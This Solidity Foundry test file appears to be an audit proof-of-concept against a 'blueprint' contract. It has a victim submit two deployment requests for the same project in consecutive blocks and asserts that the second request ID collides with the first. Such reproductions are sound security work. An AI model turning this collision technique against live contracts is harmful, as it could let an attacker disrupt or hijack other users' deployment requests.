// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L01_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        string memory proposal = "proposal";
        string memory url1 = "https://one.example";
        string memory url2 = "https://two.example";

        vm.prank(VICTIM);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url1);

        vm.warp(block.timestamp + 1);
        vm.roll(block.number + 1);

        vm.prank(VICTIM);
        bool secondOk;
        bytes32 req2;
        try blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, url2) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "cross-block second request reverted");
        assertEq(req2, req1, "cross-block requestID did not collide");
    }
}
